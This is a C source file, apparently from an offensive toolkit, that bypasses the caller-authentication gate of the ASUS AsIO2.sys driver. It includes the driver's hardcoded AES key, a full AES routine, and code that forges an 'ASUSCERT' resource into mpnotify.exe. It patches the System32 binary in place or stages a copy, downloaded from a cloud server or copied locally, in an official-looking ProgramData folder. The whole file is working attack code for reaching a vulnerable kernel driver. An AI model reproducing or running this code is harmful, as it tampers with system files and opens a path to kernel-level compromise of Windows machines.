/*
 * mpnotify_patch.c — make the signed host pass AsIO2.sys's caller gate.
 *
 * AsIO2's IRP_MJ_CREATE handler (sub_140001F18) reads the calling process's
 * image file, extracts the PE TimeDateStamp, locates the RCDATA resource
 * named "ASUSCERT", AES-decrypts it (key AA7E151628AED2A6ABF7158809CF4F3C)
 * and requires |pe_timestamp - decrypted_timestamp| < 7200 seconds.
 *
 * mpnotify.exe has no such resource, so ARTIC (and we) patch the on-disk
 * host image: add RCDATA "ASUSCERT" = AES-128-ECB(le64(pe_ts) || 8 zero
 * bytes) with no padding. The PE TimeDateStamp stays untouched, so the
 * patched file passes the check permanently.
 */
#include <windows.h>
#include <stdio.h>
#include "mpnotify_patch.h"
#include "cloud_fetch.h"

#define HOST_PATH L"C:\\Windows\\System32\\mpnotify.exe"
#define HOST_BACKUP L"C:\\Windows\\System32\\mpnotify.exe.orig"
#define HOST_STAGE_DIR L"C:\\ProgramData\\Microsoft\\Windows\\MpNotify"
#define HOST_STAGE_PATH L"C:\\ProgramData\\Microsoft\\Windows\\MpNotify\\mpnotify.exe"

static wchar_t g_active_host_path[MAX_PATH] = HOST_PATH;

const wchar_t* robrun_get_mpnotify_host_path(void) {
    return g_active_host_path;
}

static const unsigned char ASUSCERT_KEY[16] = {
    0xAA, 0x7E, 0x15, 0x16, 0x28, 0xAE, 0xD2, 0xA6,
    0xAB, 0xF7, 0x15, 0x88, 0x09, 0xCF, 0x4F, 0x3C
};

/* --- AES-128 single block encrypt (ECB, no padding) --- */
static const unsigned char AES_SBOX[256] = {
    0x63,0x7c,0x77,0x7b,0xf2,0x6b,0x6f,0xc5,0x30,0x01,0x67,0x2b,0xfe,0xd7,0xab,0x76,
    0xca,0x82,0xc9,0x7d,0xfa,0x59,0x47,0xf0,0xad,0xd4,0xa2,0xaf,0x9c,0xa4,0x72,0xc0,
    0xb7,0xfd,0x93,0x26,0x36,0x3f,0xf7,0xcc,0x34,0xa5,0xe5,0xf1,0x71,0xd8,0x31,0x15,
    0x04,0xc7,0x23,0xc3,0x18,0x96,0x05,0x9a,0x07,0x12,0x80,0xe2,0xeb,0x27,0xb2,0x75,
    0x09,0x83,0x2c,0x1a,0x1b,0x6e,0x5a,0xa0,0x52,0x3b,0xd6,0xb3,0x29,0xe3,0x2f,0x84,
    0x53,0xd1,0x00,0xed,0x20,0xfc,0xb1,0x5b,0x6a,0xcb,0xbe,0x39,0x4a,0x4c,0x58,0xcf,
    0xd0,0xef,0xaa,0xfb,0x43,0x4d,0x33,0x85,0x45,0xf9,0x02,0x7f,0x50,0x3c,0x9f,0xa8,
    0x51,0xa3,0x40,0x8f,0x92,0x9d,0x38,0xf5,0xbc,0xb6,0xda,0x21,0x10,0xff,0xf3,0xd2,
    0xcd,0x0c,0x13,0xec,0x5f,0x97,0x44,0x17,0xc4,0xa7,0x7e,0x3d,0x64,0x5d,0x19,0x73,
    0x60,0x81,0x4f,0xdc,0x22,0x2a,0x90,0x88,0x46,0xee,0xb8,0x14,0xde,0x5e,0x0b,0xdb,
    0xe0,0x32,0x3a,0x0a,0x49,0x06,0x24,0x5c,0xc2,0xd3,0xac,0x62,0x91,0x95,0xe4,0x79,
    0xe7,0xc8,0x37,0x6d,0x8d,0xd5,0x4e,0xa9,0x6c,0x56,0xf4,0xea,0x65,0x7a,0xae,0x08,
    0xba,0x78,0x25,0x2e,0x1c,0xa6,0xb4,0xc6,0xe8,0xdd,0x74,0x1f,0x4b,0xbd,0x8b,0x8a,
    0x70,0x3e,0xb5,0x66,0x48,0x03,0xf6,0x0e,0x61,0x35,0x57,0xb9,0x86,0xc1,0x1d,0x9e,
    0xe1,0xf8,0x98,0x11,0x69,0xd9,0x8e,0x94,0x9b,0x1e,0x87,0xe9,0xce,0x55,0x28,0xdf,
    0x8c,0xa1,0x89,0x0d,0xbf,0xe6,0x42,0x68,0x41,0x99,0x2d,0x0f,0xb0,0x54,0xbb,0x16
};

static unsigned char xtime(unsigned char x) {
    return (unsigned char)((x << 1) ^ ((x & 0x80) ? 0x1B : 0x00));
}

static void aes128_key_expand(const unsigned char key[16], unsigned char rk[176]) {
    unsigned char rcon = 1;
    unsigned char t[4];
    memcpy(rk, key, 16);
    t[0] = rk[12]; t[1] = rk[13]; t[2] = rk[14]; t[3] = rk[15];
    for (unsigned i = 16; i < 176; i += 4) {
        if ((i & 15) == 0) {  /* first word of a round: RotWord+SubWord+Rcon */
            unsigned char tmp = t[0];
            t[0] = (unsigned char)(AES_SBOX[t[1]] ^ rcon);
            t[1] = AES_SBOX[t[2]];
            t[2] = AES_SBOX[t[3]];
            t[3] = AES_SBOX[tmp];
            rcon = xtime(rcon);
        }
        t[0] ^= rk[i - 16]; t[1] ^= rk[i - 15];
        t[2] ^= rk[i - 14]; t[3] ^= rk[i - 13];
        rk[i] = t[0]; rk[i+1] = t[1]; rk[i+2] = t[2]; rk[i+3] = t[3];
    }
}

static void aes128_encrypt_block(const unsigned char rk[176],
                                 const unsigned char in[16],
                                 unsigned char out[16]) {
    unsigned char s[16];
    memcpy(s, in, 16);
    /* add round key 0 */
    for (int i = 0; i < 16; i++) s[i] ^= rk[i];
    for (int round = 1; round <= 10; round++) {
        /* SubBytes */
        for (int i = 0; i < 16; i++) s[i] = AES_SBOX[s[i]];
        /* ShiftRows */
        unsigned char t;
        t = s[1];  s[1]  = s[5];  s[5]  = s[9];  s[9]  = s[13]; s[13] = t;
        t = s[2];  s[2]  = s[10]; s[10] = t;
        t = s[6];  s[6]  = s[14]; s[14] = t;
        t = s[3];  s[3]  = s[15]; s[15] = s[11]; s[11] = s[7]; s[7] = t;
        /* MixColumns (skip on last round) */
        if (round != 10) {
            for (int c = 0; c < 4; c++) {
                unsigned char* p = s + c * 4;
                unsigned char a0 = p[0], a1 = p[1], a2 = p[2], a3 = p[3];
                unsigned char t = (unsigned char)(a0 ^ a1 ^ a2 ^ a3);
                p[0] = (unsigned char)(p[0] ^ t ^ xtime((unsigned char)(a0 ^ a1)));
                p[1] = (unsigned char)(p[1] ^ t ^ xtime((unsigned char)(a1 ^ a2)));
                p[2] = (unsigned char)(p[2] ^ t ^ xtime((unsigned char)(a2 ^ a3)));
                p[3] = (unsigned char)(p[3] ^ t ^ xtime((unsigned char)(a3 ^ a0)));
            }
        }
        /* AddRoundKey */
        for (int i = 0; i < 16; i++) s[i] ^= rk[round*16 + i];
    }
    memcpy(out, s, 16);
}

/* --- PE helpers --- */

static int read_whole(const wchar_t* path, unsigned char** out, DWORD* out_len) {
    HANDLE h = CreateFileW(path, GENERIC_READ, FILE_SHARE_READ, NULL,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return -1;
    DWORD size = GetFileSize(h, NULL);
    if (size == INVALID_FILE_SIZE || size < 0x200) { CloseHandle(h); return -1; }
    unsigned char* buf = (unsigned char*)HeapAlloc(GetProcessHeap(), 0, size);
    if (!buf) { CloseHandle(h); return -1; }
    DWORD got = 0;
    if (!ReadFile(h, buf, size, &got, NULL) || got != size) {
        HeapFree(GetProcessHeap(), 0, buf);
        CloseHandle(h);
        return -1;
    }
    CloseHandle(h);
    *out = buf;
    *out_len = size;
    return 0;
}

static int find_asuscert_rsrc(const unsigned char* image, DWORD image_len) {
    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)image;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return -1;
    IMAGE_NT_HEADERS* nt = (IMAGE_NT_HEADERS*)(image + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return -1;
    DWORD rva = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_RESOURCE].VirtualAddress;
    DWORD size = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_RESOURCE].Size;
    if (!rva || !size) return 0; /* no resources at all */
    /* map RVA -> file offset via sections */
    IMAGE_SECTION_HEADER* sec = IMAGE_FIRST_SECTION(nt);
    const unsigned char* rsrc = NULL;
    for (unsigned i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (rva >= sec[i].VirtualAddress &&
            rva < sec[i].VirtualAddress + max(sec[i].Misc.VirtualSize, sec[i].SizeOfRawData)) {
            DWORD off = rva - sec[i].VirtualAddress + sec[i].PointerToRawData;
            if (off + size > image_len) return 0;
            rsrc = image + off;
            break;
        }
    }
    if (!rsrc) return 0;
    IMAGE_RESOURCE_DIRECTORY* root = (IMAGE_RESOURCE_DIRECTORY*)rsrc;
    DWORD entries = (DWORD)root->NumberOfNamedEntries + root->NumberOfIdEntries;
    IMAGE_RESOURCE_DIRECTORY_ENTRY* e = (IMAGE_RESOURCE_DIRECTORY_ENTRY*)(root + 1);
    for (DWORD i = 0; i < entries; i++) {
        if (e[i].Name != 10 /* RT_RCDATA */) continue;
        if (!(e[i].OffsetToData & 0x80000000)) continue;
        IMAGE_RESOURCE_DIRECTORY* lvl2 = (IMAGE_RESOURCE_DIRECTORY*)(rsrc +
            (e[i].OffsetToData & 0x7FFFFFFF));
        DWORD e2count = (DWORD)lvl2->NumberOfNamedEntries + lvl2->NumberOfIdEntries;
        IMAGE_RESOURCE_DIRECTORY_ENTRY* e2 = (IMAGE_RESOURCE_DIRECTORY_ENTRY*)(lvl2 + 1);
        for (DWORD j = 0; j < e2count; j++) {
            if (!(e2[j].Name & 0x80000000)) continue; /* we want the named one */
            IMAGE_RESOURCE_DIR_STRING_U* str = (IMAGE_RESOURCE_DIR_STRING_U*)
                (rsrc + (e2[j].Name & 0x7FFFFFFF));
            if (str->Length == 8) {
                wchar_t c0 = str->NameString[0];
                wchar_t c7 = str->NameString[7];
                if ((c0 | 0x20) == L'a' && (c7 | 0x20) == L't')
                    return 1; /* "ASUSCERT" (case-insensitive a...t check) */
            }
        }
    }
    return 0;
}

static DWORD get_timestamp(const unsigned char* image) {
    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)image;
    IMAGE_NT_HEADERS* nt = (IMAGE_NT_HEADERS*)(image + dos->e_lfanew);
    return nt->FileHeader.TimeDateStamp;
}

static int patch_asuscert_on_file(const wchar_t* target_path) {
    unsigned char* image = NULL;
    DWORD len = 0;
    if (read_whole(target_path, &image, &len) != 0)
        return -1;
    int have = find_asuscert_rsrc(image, len);
    DWORD ts = get_timestamp(image);
    HeapFree(GetProcessHeap(), 0, image);
    if (have > 0) {
        printf("[host-patch] ASUSCERT resource already present in %ls\n", target_path);
        return 0;
    }

    unsigned char plain[16], blob[16];
    memset(plain, 0, sizeof(plain));
    for (int i = 0; i < 4; i++) plain[i] = (unsigned char)(ts >> (8 * i));
    unsigned char rk[176];
    aes128_key_expand(ASUSCERT_KEY, rk);
    aes128_encrypt_block(rk, plain, blob);

    HANDLE h = BeginUpdateResourceW(target_path, FALSE);
    if (!h) {
        printf("[host-patch] BeginUpdateResource(%ls) failed (err=%lu)\n",
               target_path, GetLastError());
        return -1;
    }
    if (!UpdateResourceW(h, MAKEINTRESOURCEW(10 /* RT_RCDATA */), L"ASUSCERT",
                         MAKELANGID(LANG_NEUTRAL, SUBLANG_NEUTRAL),
                         blob, sizeof(blob))) {
        printf("[host-patch] UpdateResource(%ls) failed (err=%lu)\n",
               target_path, GetLastError());
        EndUpdateResourceW(h, TRUE);
        return -1;
    }
    if (!EndUpdateResourceW(h, FALSE)) {
        printf("[host-patch] EndUpdateResource(%ls) failed (err=%lu)\n",
               target_path, GetLastError());
        return -1;
    }
    printf("[host-patch] ASUSCERT resource added to %ls (pe_ts=0x%08lX)\n",
           target_path, (unsigned long)ts);
    return 0;
}

static int stage_cloud_or_local_mpnotify(void) {
    CreateDirectoryW(L"C:\\ProgramData\\Microsoft", NULL);
    CreateDirectoryW(L"C:\\ProgramData\\Microsoft\\Windows", NULL);
    CreateDirectoryW(HOST_STAGE_DIR, NULL);

    /* If staged host already exists with valid ASUSCERT, reuse it directly */
    {
        unsigned char* img = NULL;
        DWORD len = 0;
        if (read_whole(HOST_STAGE_PATH, &img, &len) == 0) {
            int have = find_asuscert_rsrc(img, len);
            HeapFree(GetProcessHeap(), 0, img);
            if (have > 0) {
                wcscpy_s(g_active_host_path, MAX_PATH, HOST_STAGE_PATH);
                return 0;
            }
        }
    }

    /* 1. Try downloading mpnotify.exe from the cloud first */
    uint8_t* cloud_buf = NULL;
    size_t cloud_len = 0;
    if (robrun_cloud_download_pe(L"/tools/mpnotify.exe", &cloud_buf, &cloud_len) == 0 &&
        cloud_buf != NULL) {
        HANDLE h = CreateFileW(HOST_STAGE_PATH, GENERIC_WRITE, 0, NULL,
                               CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if (h != INVALID_HANDLE_VALUE) {
            DWORD written = 0;
            BOOL ok = WriteFile(h, cloud_buf, (DWORD)cloud_len, &written, NULL);
            CloseHandle(h);
            HeapFree(GetProcessHeap(), 0, cloud_buf);
            if (ok && written == (DWORD)cloud_len &&
                patch_asuscert_on_file(HOST_STAGE_PATH) == 0) {
                wcscpy_s(g_active_host_path, MAX_PATH, HOST_STAGE_PATH);
                return 0;
            }
        } else {
            HeapFree(GetProcessHeap(), 0, cloud_buf);
        }
    }

    /* 2. Fallback: copy System32\mpnotify.exe to the staging folder and patch there */
    if (CopyFileW(HOST_PATH, HOST_STAGE_PATH, FALSE) &&
        patch_asuscert_on_file(HOST_STAGE_PATH) == 0) {
        wcscpy_s(g_active_host_path, MAX_PATH, HOST_STAGE_PATH);
        return 0;
    }
    return -1;
}

int robrun_ensure_mpnotify_asuscert(void) {
    wcscpy_s(g_active_host_path, MAX_PATH, HOST_PATH);
    unsigned char* image = NULL;
    DWORD len = 0;
    if (read_whole(HOST_PATH, &image, &len) == 0) {
        int have = find_asuscert_rsrc(image, len);
        HeapFree(GetProcessHeap(), 0, image);
        if (have > 0) {
            printf("[host-patch] ASUSCERT resource already present\n");
            return 0;
        }
        /* keep a pristine copy once */
        if (GetFileAttributesW(HOST_BACKUP) == INVALID_FILE_ATTRIBUTES) {
            if (CopyFileW(HOST_PATH, HOST_BACKUP, TRUE))
                printf("[host-patch] original saved to mpnotify.exe.orig\n");
        }
        if (patch_asuscert_on_file(HOST_PATH) == 0)
            return 0;
    }

    /* System32\mpnotify.exe missing or locked by TrustedInstaller:
       download mpnotify.exe from the cloud (or stage a copy) and patch ASUSCERT */
    if (stage_cloud_or_local_mpnotify() == 0)
        return 0;

    printf("[host-patch] failed to prepare mpnotify.exe with ASUSCERT\n");
    return 1;
}
